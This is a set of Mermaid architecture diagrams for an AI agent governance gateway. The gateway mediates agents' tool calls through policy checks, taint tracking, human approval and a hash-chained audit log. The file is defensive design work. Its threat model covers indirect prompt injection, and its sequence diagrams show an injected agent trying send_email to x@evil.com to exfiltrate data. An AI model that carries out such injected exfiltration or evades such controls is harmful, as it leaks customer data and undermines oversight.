# AGG — All Diagrams (single file)

Every diagram for the Agent Governance Gateway, in reading order. Open this file in any Mermaid-capable viewer (GitHub, VS Code, Obsidian, mermaid.live).

**Legend:** solid arrow = synchronous request path · dashed arrow = asynchronous / side channel · `PEP` = policy enforcement point · `PDP` = policy decision point.

---

## 1. System context — who talks to whom

```mermaid
flowchart TB
    subgraph EXT["External / untrusted"]
        ATT["Malicious content<br/>web · tickets · docs · email"]
        AG["AI agent<br/>customer-built or vendor"]
    end

    subgraph CUST["Customer environment — trust authority"]
        IDP["Identity provider<br/>OIDC / mTLS"]
        REG["Tool registry<br/>schema · risk tier · data class"]
        GW["AGG DATA PLANE<br/>single tenant · in-VPC"]
        TOOLS["Internal tools / MCP servers"]
        DATA[("Customer data")]
        LOG[("Append-only decision log")]
        APR["Approver"]
        SIEM["SIEM / export"]
        REP["Report generator<br/>offline job"]
        ADMIN["Platform / security engineer"]
    end

    subgraph VEND["Vendor — optional, never in request path"]
        CP["Control plane<br/>license · signed templates"]
    end

    ATT -->|"indirect injection"| AG
    AG -->|"tool call"| GW
    GW -->|"validate identity"| IDP
    GW -->|"load tool metadata"| REG
    GW -->|"allow / deny / mask"| TOOLS
    TOOLS --> DATA
    TOOLS -->|"result"| GW
    GW -->|"audit event"| LOG
    GW -.->|"alert"| SIEM
    GW <-->|"approval request / decision"| APR
    ADMIN --> REG
    ADMIN --> GW
    LOG --> REP
    REP -.->|"aggregate only"| CP
    CP -.->|"signed policy templates"| GW
```

---

## 2. Trust boundaries — what is trusted for what

```mermaid
flowchart LR
    AG["Agent runtime<br/><b>UNTRUSTED intent</b>"]
    GW["AGG data plane<br/><b>TRUSTED enforcement point</b>"]
    POL["Policy store<br/><b>signed, customer-controlled</b>"]
    TOOL["Tool / MCP server<br/><b>SEMI-TRUSTED</b><br/>may be compromised"]
    HUM["Human approver<br/><b>trusted identity, fallible judgement</b>"]
    LOG[("Audit log<br/><b>tamper-evident after verify</b>")]
    VEN["Vendor control plane<br/><b>LOW TRUST</b>"]
    IDP["Identity provider<br/><b>TRUSTED for identity</b>"]

    AG -->|"TB-1 · tool name + args<br/>assume hostile"| GW
    POL -->|"TB-2 · signed bundle"| GW
    GW -->|"TB-3 · sanitized call<br/>tool result is hostile input"| TOOL
    GW <-->|"TB-4 · redacted context<br/>signed decision"| HUM
    GW -->|"TB-5 · append-only"| LOG
    GW -.->|"TB-6 · no raw payloads"| VEN
    VEN -.->|"templates only"| GW
    IDP -->|"TB-7 · token claims"| GW
```

| Boundary | Must assume | Control |
|---|---|---|
| TB-1 | args carry injected instructions, PII, over-wide filters | schema normalize, scan, taint, policy |
| TB-2 | policy can be stale or tampered | signature + lint + last-known-good |
| TB-3 | tool result is a second-stage injection vector | scan result, taint next turn |
| TB-4 | approver rushed, phished, coerced | step-up auth, `seen_context_hash`, timeout=deny |
| TB-5 | admin may try to delete records | append-only grant + hash chain |
| TB-6 | vendor is not an enforcement authority | no raw payloads, templates only |
| TB-7 | agent may self-declare a role | local strict token validation |

---

## 3. Network placement — the choke point

```mermaid
flowchart LR
    U["User / system request"] --> AG["Agent"]
    AG -->|"MCP endpoint repointed to AGG"| GW["AGG"]
    GW -->|"only permitted path"| T["Protected tools"]
    AG -.->|"MUST BE BLOCKED<br/>at network layer"| T
    GW -.->|"health / metrics"| MON["Monitoring"]
```

> Install requirement: the agent's network identity must have **no route** to protected tools. Otherwise the gateway is advisory and evidence is incomplete.

---

## 4. Component architecture — modules and stores

```mermaid
flowchart TB
    subgraph AGENTSIDE["Agent host — unmodified"]
        AG["Agent / MCP client"]
    end

    subgraph DP["AGG data plane — customer VPC"]
        PXY["pep<br/>MCP proxy · PEP"]
        IDN["idn<br/>identity resolver"]
        REG["registry<br/>tool catalog"]
        PDP["pdp<br/>policy engine"]
        TNT["taint<br/>session state"]
        SCN["scanner<br/>PII · secrets · injection"]
        APR["approval<br/>queue + tokens"]
        AUD["audit<br/>hash-chain writer"]
        CFG["config<br/>loader · validator"]
        RPT["report<br/>offline job"]
    end

    subgraph STORES["Customer-managed stores"]
        PDB[("policy bundle")]
        SDB[("session store")]
        LDB[("append-only log")]
        KMS["KMS / signing keys"]
    end

    subgraph DWN["Downstream"]
        TOOL["protected tools"]
        HUMAN["approver channel"]
        SIEM["SIEM"]
    end

    AG --> PXY
    PXY --> IDN
    PXY --> REG
    PXY --> SCN
    PXY --> TNT
    PXY --> PDP
    PDP --> APR
    PXY --> TOOL
    TOOL --> PXY
    PXY --> AUD
    AUD --> LDB
    AUD -.-> SIEM
    TNT --> SDB
    CFG --> PDB
    CFG --> KMS
    APR <--> HUMAN
    LDB --> RPT
```

---

## 5. Request pipeline — order is a security decision

```mermaid
flowchart LR
    R["1 receive<br/>MCP call"] --> N["2 normalize<br/>against schema"]
    N --> I["3 identify<br/>agent + session"]
    I --> C["4 classify<br/>PII · secret · injection"]
    C --> T["5 taint update<br/>session state"]
    T --> D["6 decide<br/>pdp"]
    D --> O["7 obligations<br/>mask · approve · log"]
    O --> F["8 forward<br/>to tool"]
    F --> B["9 scan result<br/>+ taint"]
    B --> L["10 audit<br/>pre + post"]
```

Why: normalize before scan (blocks type-confusion bypass) · identify before classify (no work for anonymous callers) · decide before forward (no check-then-call race) · audit both sides (call and result are separate evidence).

---

## 6. Core data objects

```mermaid
classDiagram
    class Principal {
      +string agent_id
      +string team
      +string env
      +string trust_tier
      +string session_id
    }
    class ToolDescriptor {
      +string name
      +string version
      +string risk_tier
      +string[] data_classes
      +bool egress
      +bool irreversible
      +json schema
    }
    class Decision {
      +enum effect
      +bool simulated
      +string[] reasons
      +string[] obligations
      +string policy_id
      +string policy_version
      +string[] rule_ids
    }
    class SessionState {
      +string session_id
      +string[] taints
      +map provenance_hints
      +int risk_score
      +timestamp updated_at
    }
    class AuditEvent {
      +string event_id
      +bigint seq
      +timestamp ts
      +string args_digest
      +json args_redacted
      +Decision decision
      +Finding[] findings
      +string approval_id
      +bool evidence_incomplete
      +string prev_hash
      +string hash
    }
    Principal --> Decision
    ToolDescriptor --> Decision
    SessionState --> Decision
    Decision --> AuditEvent
```

`args_digest` = HMAC with customer key → match later without storing plaintext.

---

## 7. Sequence — benign call (enforce, allowed)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant I as Identity + Registry
    participant S as Scanner + Taint
    participant P as Policy Engine
    participant T as Tool
    participant L as Audit Log

    A->>G: tools/call get_customer {id:C123}
    G->>I: resolve principal + descriptor
    I-->>G: read tier · schema
    G->>S: normalize + scan
    S-->>G: clean
    G->>P: evaluate
    P-->>G: ALLOW
    G->>L: append pre-call
    G->>T: forward
    T-->>G: result
    G->>S: scan result
    S-->>G: clean
    G->>L: append post-call
    G-->>A: result
```

---

## 8. Sequence — blocked attack (tainted exfiltration)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant S as Scanner + Taint
    participant P as Policy Engine
    participant T as Egress tool
    participant L as Audit Log

    Note over A,S: earlier read of untrusted doc tainted session
    A->>G: tools/call send_email {to:x@evil.com}
    G->>S: scan args
    S-->>G: pii.phone + untrusted.external
    G->>P: evaluate enforce
    P-->>G: DENY tainted_egress
    G->>L: append denial
    G-->>A: POLICY_DENIED
    Note over G,T: tool never called
```

---

## 9. Sequence — approval required

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant P as Policy Engine
    participant Q as Approval Service
    participant H as Human
    participant T as Payments Tool
    participant L as Audit Log

    A->>G: refund_payment {amount:1200}
    G->>P: evaluate
    P-->>G: REQUIRE_APPROVAL
    G->>L: append pending
    G->>Q: create request
    Q-->>H: redacted context + taint chain
    H-->>Q: approve + step-up + justification
    Q-->>G: signed token
    G->>P: re-check policy unchanged
    G->>T: execute
    T-->>G: success
    G->>L: append approved + executed
    G-->>A: result
```

Timeout path: `Q-->>G: EXPIRED` → `G->>L: denied_timeout` → `G-->>A: POLICY_DENIED(timeout)`.

---

## 10. Sequence — monitor-only (same call, no block)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant P as Policy Engine
    participant T as Tool
    participant L as Audit Log

    A->>G: send_email {to:x@evil.com}
    G->>P: evaluate monitor
    P-->>G: WOULD_DENY simulated=true
    G->>L: append simulated denial
    G->>T: forward anyway
    T-->>G: result
    G->>L: append post-call
    G-->>A: result
```

Monitor and enforce share one pipeline; only step 7 differs.

---

## 11. Policy decision flow — fixed precedence

```mermaid
flowchart TD
    S["EvalContext<br/>principal · tool · args · findings · taints · mode"] --> H{"explicit DENY<br/>matches?"}
    H -->|"yes"| DENY["DENY<br/>+ reasons + rule_ids"]
    H -->|"no"| R{"REQUIRE_APPROVAL<br/>matches?"}
    R -->|"yes"| APR["REQUIRE_APPROVAL<br/>+ approver + obligations"]
    R -->|"no"| A{"ALLOW<br/>matches?"}
    A -->|"yes"| ALLOW["ALLOW<br/>+ obligations"]
    A -->|"no"| DD["DENY<br/>no_matching_allow<br/><i>hardcoded default</i>"]
    DENY --> M{"mode?"}
    APR --> M
    ALLOW --> OUT["execute"]
    DD --> M
    M -->|"enforce"| OUT2["apply effect"]
    M -->|"monitor"| SIM["record simulated<br/>then execute"]
```

Precedence: `DENY > REQUIRE_APPROVAL > ALLOW > implicit DENY`.

---

## 12. Taint / provenance lifecycle

```mermaid
stateDiagram-v2
    [*] --> Clean
    Clean --> Untrusted: read external source
    Clean --> PiiTainted: PII detected in args/result
    Untrusted --> UntrustedPii: PII detected
    PiiTainted --> UntrustedPii: untrusted source read
    Untrusted --> Decayed: window elapsed
    PiiTainted --> Decayed: window elapsed
    UntrustedPii --> Decayed: window elapsed
    Decayed --> Clean: session reset
    UntrustedPii --> Blocked: egress attempt
    Blocked --> [*]: denied + logged
    Clean --> [*]: session end
```

Taint is **approximate**. It can over-taint (false positive: benign call needs approval) or miss (false negative: encoded/fragmented data). Both rates are measured, not asserted.

---

## 13. Audit hash chain

```mermaid
flowchart LR
    E1["evt 1<br/>hash h1"] --> E2["evt 2<br/>hash h2 = H(h1 + json2)"]
    E2 --> E3["evt 3<br/>hash h3 = H(h2 + json3)"]
    E3 --> E4["evt 4<br/>hash h4 = H(h3 + json4)"]
    E4 --> HEAD[("chain head<br/>h4")]
    HEAD --> VER["verify.sh<br/>recompute from evt 1"]
    VER --> R{"matches head?"}
    R -->|"yes"| OK["intact"]
    R -->|"no"| TAMPER["tampered at first mismatch"]
```

`hash = sha256(prev_hash + "\n" + canonical_json(event))` · gaps in `seq` are themselves evidence.

---

## 14. Config / policy reload — safe rollout

```mermaid
sequenceDiagram
    autonumber
    participant AD as Security engineer
    participant CF as Config loader
    participant V as Validator
    participant PE as Policy engine
    participant L as Audit log

    AD->>CF: deploy signed bundle v1.4
    CF->>V: schema · signature · lint · default-deny check
    alt valid
        V-->>CF: ok
        CF->>PE: atomic swap
        CF->>L: policy_activated v1.4
    else invalid
        V-->>CF: errors
        CF->>L: policy_rejected
        Note over PE: keep last-known-good
    end
```

---

## 15. Deployment topology

```mermaid
flowchart TB
    subgraph HOST["Customer VPC — 1 namespace"]
        AG["agent pod"]
        subgraph AGGN["agg namespace"]
            P1["agg replica A"]
            P2["agg replica B<br/>standby"]
        end
        PG[("Postgres<br/>sessions · decisions · approvals")]
        OBJ[("Object store / WORM<br/>audit JSONL")]
    end
    IDP["IdP"]
    TOOLS["protected tools<br/>separate network segment"]

    AG -->|"MCP"| P1
    AG -.->|"no direct route"| TOOLS
    P1 <--> PG
    P1 --> OBJ
    P1 --> IDP
    P1 --> TOOLS
```

---

## 16. Failure behaviour by tool class

```mermaid
flowchart TD
    F["dependency fails:<br/>pdp · taint · scanner · audit · approval"] --> Q{"tool class?"}
    Q -->|"read"| R["allow + evidence_incomplete=true"]
    Q -->|"write_reversible"| W["deny"]
    Q -->|"money / irreversible"| M["deny"]
    Q -->|"egress"| E["deny"]
    R --> LOG["log the degradation"]
    W --> LOG
    M --> LOG
    E --> LOG
```

Rule: uncertainty resolves toward denying the **risky class**, not toward denying everything.

---

## 17. One call, end to end (the summary diagram)

```mermaid
flowchart LR
    A["Agent call<br/>tool + args"] --> P["pep<br/>normalize"]
    P --> I["idn<br/>who"]
    I --> S["scanner<br/>what data"]
    S --> T["taint<br/>session risk"]
    T --> D["pdp<br/>decision"]
    D -->|"ALLOW"| X["tool"]
    D -->|"DENY"| BL["block + reason"]
    D -->|"APPROVE"| H["human<br/>step-up"]
    H -->|"yes"| X
    H -->|"no / timeout"| BL
    X --> RS["scan result<br/>update taint"]
    RS --> AU["audit<br/>hash chain"]
    BL --> AU
    AU --> EV["evidence pack<br/>decisions · approvals · access map"]
    EV --> AUD["auditor verifies<br/>without AGG"]
```

---

## 18. Adoption path (how a customer reaches this)

```mermaid
flowchart LR
    D["discover"] --> Q["security review"] --> I["install<br/>1 agent · read tools"] --> M["MONITOR<br/>1-2 weeks"]
    M --> C["calibrate<br/>+ rehearse approvals"] --> E["ENFORCE<br/>one team"]
    E --> X["expand"] --> R["audit evidence pack"]
```
